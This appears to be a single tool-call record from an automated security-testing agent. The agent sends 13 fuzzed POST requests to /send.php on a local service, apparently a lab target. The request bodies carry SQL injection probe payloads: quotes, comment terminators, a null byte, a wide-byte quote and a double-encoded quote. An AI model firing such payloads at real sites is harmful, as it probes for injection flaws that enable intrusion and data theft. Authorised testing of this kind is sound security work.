# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"content-type":"application/x-www-form-urlencoded","fuzztag":true,"max-body-size":80,"max-requests":13,"method":"POST","packet":"POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {{len({{params(payload)}})}}\r\n\r\n{{params(payload)}}","redirect-times":0,"timeout":20,"variables":{"payload":["email=e@t.com\u0026fullname=a\u0026phone=1\u0026subject=s","email=e@t.com\u0026fullname=a%5c\u0026phone=1\u0026subject=s","email=e@t.com\u0026fullname=a'\u0026phone=1\u0026subject=s","email=e@t.com\u0026fullname=a')\u0026phone=1\u0026subject=s","email=e@t.com\u0026fullname=a'||'\u0026phone=1\u0026subject=s","email=e@t.com\u0026fullname=a'-- -\u0026phone=1\u0026subject=s","email=e@t.com\u0026fullname=a'%23\u0026phone=1\u0026subject=s","email=e@t.com\u0026fullname=a\u0026phone=1\u0026subject=s'","email=e@t.com\u0026fullname=a\u0026phone=1\u0026subject=s\\","email=e@t.com\u0026fullname=a\u0026phone=1\u0026subject=s'-- -","email=e@t.com\u0026fullname=a\u0026phone=1\u0026subject=s%00","email=%BF%27\u0026fullname=a\u0026phone=1\u0026subject=s","email=e@t.com\u0026fullname=a%2527\u0026phone=1\u0026subject=s"]}},"identifier":"probe_syntax_variants"}
```

